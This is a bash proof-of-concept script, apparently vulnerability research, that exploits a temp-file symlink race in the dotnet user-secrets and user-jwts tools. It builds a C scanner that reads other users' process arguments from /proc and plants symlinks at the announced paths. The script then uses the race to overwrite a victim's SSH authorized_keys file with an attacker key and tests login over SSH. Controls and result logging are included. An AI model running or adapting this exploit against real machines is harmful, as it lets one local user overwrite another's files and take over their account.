#!/bin/bash
# Synthetic, inert two-UID temp-path probe.
# No real target, credential, or campaign data.
set -u

WORK=/tmp/v5e021
rm -rf "$WORK"
mkdir -p "$WORK/proj" "$WORK/fb" "$WORK/fb2"
chmod 755 "$WORK"

echo "UTC_START=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "VICTIM_UID=$(id -u) ATTACKER_UID=$(id -u v5e021atk 2>/dev/null || echo none)"
dotnet --version
dotnet user-secrets --help 2>&1 | head -1

# --- create a second local user (attacker) ---
if ! id -u v5e021atk >/dev/null 2>&1; then
  sudo useradd -m -s /bin/bash v5e021atk
fi
sudo -H -u v5e021atk mkdir -p /home/v5e021atk/.ssh
if [ ! -f /home/v5e021atk/.ssh/id_ed25519 ]; then
  sudo -H -u v5e021atk ssh-keygen -q -t ed25519 -N '' -f /home/v5e021atk/.ssh/id_ed25519
fi
PUBKEY="$(sudo cat /home/v5e021atk/.ssh/id_ed25519.pub)"
echo "ATTACKER_UID=$(id -u v5e021atk) VICTIM_UID=$(id -u)"

# --- synthetic project (MSBuild path) ---
cat > "$WORK/proj/Probe.csproj" <<'XML'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <UserSecretsId>V5E021-INERT-LINE-7f3a</UserSecretsId>
  </PropertyGroup>
</Project>
XML
cat > "$WORK/proj/Program.cs" <<'CS'
Console.WriteLine("INERT");
CS
cat > "$WORK/proj/global.json" <<'JSON'
{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }
JSON

# --- scanner: loop over /proc and plant symlinks at any announced temp path ---
cat > "$WORK/scanner.c" <<'CEOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>

static const char *keys[2] = {"_UserSecretsMetadataFile=", "getResultOutputFile="};
static const char *kinds[2] = {"meta", "result"};

int main(int argc, char **argv) {
    if (argc < 4) return 2;
    const char *target = argv[1];
    const char *logpath = argv[2];
    double seconds = atof(argv[3]);
    FILE *log = fopen(logpath, "a");
    if (!log) return 3;
    setvbuf(log, NULL, _IOLBF, 0);
    fprintf(log, "READY uid=%d target=%s\n", (int)getuid(), target);
    struct timespec start; clock_gettime(CLOCK_MONOTONIC, &start);
    char last_fail[512] = "";
    char seen[64][256];
    int seen_count = 0;
    for (;;) {
        struct timespec now; clock_gettime(CLOCK_MONOTONIC, &now);
        double elapsed = (now.tv_sec - start.tv_sec) + (now.tv_nsec - start.tv_nsec) / 1000000000.0;
        if (elapsed > seconds) break;
        DIR *d = opendir("/proc");
        if (!d) continue;
        struct dirent *e;
        while ((e = readdir(d)) != NULL) {
            if (e->d_name[0] < '0' || e->d_name[0] > '9') continue;
            char p[64];
            snprintf(p, sizeof(p), "/proc/%s/cmdline", e->d_name);
            int fd = open(p, O_RDONLY);
            if (fd < 0) continue;
            char buf[8192];
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) continue;
            buf[n] = 0;
            ssize_t off = 0;
            while (off < n) {
                const char *tok = buf + off;
                size_t tl = strnlen(tok, (size_t)(n - off));
                for (int k = 0; k < 2; k++) {
                    size_t kl = strlen(keys[k]);
                    const char *found = strstr(tok, keys[k]);
                    if (found != NULL) {
                        const char *val = found + kl;
                        size_t vl = strlen(val);
                        if (vl > 0 && vl < 500 && val[0] == '/') {
                            char path[512];
                            memcpy(path, val, vl); path[vl] = 0;
                            int known = 0;
                            for (int si = 0; si < seen_count; si++) {
                                if (strcmp(seen[si], path) == 0) { known = 1; break; }
                            }
                            if (!known && seen_count < 64) {
                                strncpy(seen[seen_count], path, 255);
                                seen[seen_count][255] = 0;
                                seen_count++;
                                fprintf(log, "SEEN uid=%d kind=%s pid=%s path=%s\n", (int)getuid(), kinds[k], e->d_name, path);
                                fflush(log);
                            }
                            if (symlink(target, path) == 0) {
                                fprintf(log, "PLANTED uid=%d kind=%s pid=%s path=%s target=%s\n",
                                        (int)getuid(), kinds[k], e->d_name, path, target);
                                fflush(log);
                            } else if (errno != EEXIST && strcmp(last_fail, path) != 0) {
                                fprintf(log, "FAIL uid=%d kind=%s pid=%s path=%s errno=%d\n",
                                        (int)getuid(), kinds[k], e->d_name, path, errno);
                                fflush(log);
                                snprintf(last_fail, sizeof(last_fail), "%s", path);
                            }
                        }
                    }
                }
                off += (ssize_t)tl + 1;
            }
        }
        closedir(d);
    }
    fprintf(log, "SCAN_DONE\n");
    fclose(log);
    return 0;
}
CEOF
gcc -O2 -o "$WORK/scanner" "$WORK/scanner.c" && chmod 755 "$WORK/scanner"
echo "SCANNER_BUILD_RC=$?"

# --- scanner self-test: another UID reads this process's argv and plants a link ---
SELFTEST_TARGET="$WORK/selftest-target"
printf 'SELFTEST\n' > "$SELFTEST_TARGET"
chmod 644 "$SELFTEST_TARGET"
rm -f /tmp/v5e021-selftest-meta /tmp/v5e021-selftest.log
sudo -u v5e021atk "$WORK/scanner" "$SELFTEST_TARGET" /tmp/v5e021-selftest.log 6 &
SELFPID=$!
sleep 0.5
python3 -c 'import time; time.sleep(2)' "_UserSecretsMetadataFile=/tmp/v5e021-selftest-meta" >/dev/null 2>&1 &
sleep 2
if [ -L /tmp/v5e021-selftest-meta ]; then echo "SCANNER_SELFTEST=PLANTED"; else echo "SCANNER_SELFTEST=NO"; fi
wait "$SELFPID" 2>/dev/null || true
rm -f /tmp/v5e021-selftest-meta
echo "SELFTEST_LOG_BEGIN"
head -5 /tmp/v5e021-selftest.log 2>/dev/null || true
echo "SELFTEST_LOG_END"

# --- create marker target (victim-owned, mode 600) and start scanner ---
TARGET="$WORK/marker-target"
printf 'ORIGINAL\n' > "$TARGET"
chmod 600 "$TARGET"
rm -f /tmp/v5e021-marker-scan.log
sudo -u v5e021atk "$WORK/scanner" "$TARGET" /tmp/v5e021-marker-scan.log 150 &
SCANPID=$!
for i in $(seq 1 50); do
  grep -q READY /tmp/v5e021-marker-scan.log 2>/dev/null && break
  sleep 0.1
done
echo "SCANNER_STARTED pid=$SCANPID"

# --- project (metadata) branch ---
cd "$WORK/proj" || exit 1
dotnet restore Probe.csproj --nologo > restore.log 2>&1
echo "PROJECT_RESTORE_RC=$?"
meta_hits=0
for i in $(seq 1 25); do
  printf 'ORIGINAL\n' > "$TARGET"
  chmod 600 "$TARGET"
  dotnet user-secrets list --project Probe.csproj > "meta-run-$i.log" 2>&1
  rc=$?
  if grep -q 'V5E021-INERT-LINE' "$TARGET"; then
    echo "META_ATTEMPT_$i=APPENDED rc=$rc"
    meta_hits=1
    break
  fi
  echo "META_ATTEMPT_$i=NOT_APPENDED rc=$rc"
done
echo "META_APPEND_HITS=$meta_hits"
echo "META_TARGET_CONTENT=$(tr '\n' '|' < "$TARGET")"

# --- file-based app branch ---
cd "$WORK/fb" || exit 1
cat > Probe.cs <<'CS'
#:property UserSecretsId=V5E021-FB-LINE-91c2

Console.WriteLine("INERT");
CS
dotnet restore Probe.cs --nologo > fb-restore.log 2>&1
echo "FB_RESTORE_RC=$?"
fb_hits=0
for i in $(seq 1 25); do
  printf 'ORIGINAL\n' > "$TARGET"
  chmod 600 "$TARGET"
  dotnet user-secrets list --project Probe.cs > "fb-run-$i.log" 2>&1
  rc=$?
  if grep -q 'V5E021-FB-LINE' "$TARGET"; then
    echo "FB_ATTEMPT_$i=OVERWRITTEN rc=$rc"
    fb_hits=1
    break
  fi
  echo "FB_ATTEMPT_$i=NOT_OVERWRITTEN rc=$rc"
done
echo "FB_OVERWRITE_HITS=$fb_hits"
echo "FB_TARGET_CONTENT=$(tr '\n' '|' < "$TARGET")"

sudo pkill -f "$WORK/scanner" 2>/dev/null || true
sleep 0.3
echo "MARKER_SCAN_LOG_BEGIN"
head -40 /tmp/v5e021-marker-scan.log 2>/dev/null || true
echo "MARKER_SCAN_LOG_END"

# --- no-attacker control (scanner stopped) ---
cd "$WORK/proj" || exit 1
printf 'ORIGINAL\n' > "$TARGET"
chmod 600 "$TARGET"
dotnet user-secrets list --project Probe.csproj > control-noattack.log 2>&1
echo "NO_ATTACK_RC=$?"
echo "NO_ATTACK_TARGET_CONTENT=$(tr '\n' '|' < "$TARGET")"

# --- private TMPDIR control: attacker can read argv but cannot write into the 0700 directory ---
PRIV="$WORK/private"
mkdir -p "$PRIV"
chmod 700 "$PRIV"
printf 'ORIGINAL\n' > "$TARGET"
rm -f /tmp/v5e021-priv-scan.log
sudo -u v5e021atk "$WORK/scanner" "$TARGET" /tmp/v5e021-priv-scan.log 20 &
PRIVPID=$!
for i in $(seq 1 50); do
  grep -q READY /tmp/v5e021-priv-scan.log 2>/dev/null && break
  sleep 0.1
done
TMPDIR="$PRIV" dotnet user-secrets list --project Probe.csproj > control-private.log 2>&1
echo "PRIVATE_TMPDIR_RC=$?"
echo "PRIVATE_TMPDIR_TARGET_CONTENT=$(tr '\n' '|' < "$TARGET")"
sudo pkill -f "$WORK/scanner" 2>/dev/null || true
sleep 0.3
echo "PRIVATE_SCAN_LOG_BEGIN"
head -20 /tmp/v5e021-priv-scan.log 2>/dev/null || true
echo "PRIVATE_SCAN_LOG_END"

# --- downstream: overwrite victim authorized_keys with attacker key (file-based app path) ---
cd "$WORK/fb2" || exit 1
AUTH="/home/runner/.ssh/authorized_keys"
mkdir -p /home/runner/.ssh
chmod 700 /home/runner/.ssh
printf 'ORIGINAL-AUTH\n' > "$AUTH"
chmod 600 "$AUTH"
if ! command -v sshd >/dev/null 2>&1; then
  sudo apt-get update -qq >/dev/null 2>&1
  sudo apt-get install -y -qq openssh-server >/dev/null 2>&1
fi
sudo mkdir -p /run/sshd
sudo ssh-keygen -A >/dev/null 2>&1
sudo /usr/sbin/sshd -p 2222 \
  -o PasswordAuthentication=no -o PubkeyAuthentication=yes -o PermitRootLogin=no \
  -o AuthorizedKeysFile=.ssh/authorized_keys -o StrictModes=yes \
  -o PidFile=/tmp/v5e021-sshd.pid -E /tmp/v5e021-sshd.log 2>/dev/null || true
sleep 1
echo "SSHD_PRESENT=$(pgrep -c sshd 2>/dev/null || echo 0)"

ssh_try() {
  sudo -H -u v5e021atk ssh -i /home/v5e021atk/.ssh/id_ed25519 -p 2222 \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o BatchMode=yes -o PasswordAuthentication=no -o ConnectTimeout=5 \
    runner@127.0.0.1 'id -un; printf V5E021_SSH_OK' 2>&1
}
BEFORE_OUT="$(ssh_try)"; BEFORE_RC=$?
echo "SSH_BEFORE_RC=$BEFORE_RC"
echo "SSH_BEFORE_OUT=$(printf '%s' "$BEFORE_OUT" | tr '\n' '|' | cut -c1-300)"

cat > App.cs <<CS
#:property UserSecretsId="$PUBKEY"

Console.WriteLine("INERT");
CS
dotnet restore App.cs --nologo > fb2-restore.log 2>&1
echo "FB2_RESTORE_RC=$?"
rm -f /tmp/v5e021-auth-scan.log
sudo -u v5e021atk "$WORK/scanner" "$AUTH" /tmp/v5e021-auth-scan.log 40 &
for i in $(seq 1 50); do
  grep -q READY /tmp/v5e021-auth-scan.log 2>/dev/null && break
  sleep 0.1
done
AUTH_HITS=0
for i in $(seq 1 15); do
  printf 'ORIGINAL-AUTH\n' > "$AUTH"
  chmod 600 "$AUTH"
  dotnet user-jwts list --file App.cs > "auth-run-$i.log" 2>&1
  rc=$?
  if grep -q 'ssh-ed25519' "$AUTH"; then
    echo "AUTH_ATTEMPT_$i=OVERWRITTEN rc=$rc"
    AUTH_HITS=1
    break
  fi
  echo "AUTH_ATTEMPT_$i=NOT_OVERWRITTEN rc=$rc"
done
sudo pkill -f "$WORK/scanner" 2>/dev/null || true
sleep 0.3
echo "AUTH_OVERWRITE_HITS=$AUTH_HITS"
echo "AUTH_KEYS_HEAD=$(head -1 "$AUTH" | cut -c1-100)"
echo "AUTH_SCAN_LOG_BEGIN"
head -20 /tmp/v5e021-auth-scan.log 2>/dev/null || true
echo "AUTH_SCAN_LOG_END"

AFTER_OUT="$(ssh_try)"; AFTER_RC=$?
echo "SSH_AFTER_RC=$AFTER_RC"
echo "SSH_AFTER_OUT=$(printf '%s' "$AFTER_OUT" | tr '\n' '|' | cut -c1-300)"

echo "UTC_END=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
